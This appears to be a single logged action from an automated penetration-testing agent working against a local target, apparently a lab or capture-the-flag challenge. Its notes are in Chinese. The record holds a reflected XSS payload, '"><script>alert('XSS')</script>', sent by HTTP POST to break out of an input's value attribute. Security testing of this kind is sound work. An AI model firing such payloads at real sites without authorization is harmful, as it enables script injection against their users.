# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: Payload被反射在value属性内，需突破属性上下文触发执行

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if payload breaks out of value attribute and reflects unencoded","directly_call_identifier":"xss_break_out_of_value_attr","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"solution=\"\u003e\u003cscript\u003ealert('XSS')\u003c/script\u003e","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32854/page"},"human_readable_thought":"Payload被反射在value属性内，需突破属性上下文触发执行","identifier":"xss_break_out_of_value_attr","next_movements":[{"content":"对识别到的输入点发送XSS payload并观察响应","id":"test_xss_injection","op":"doing"}]}
```

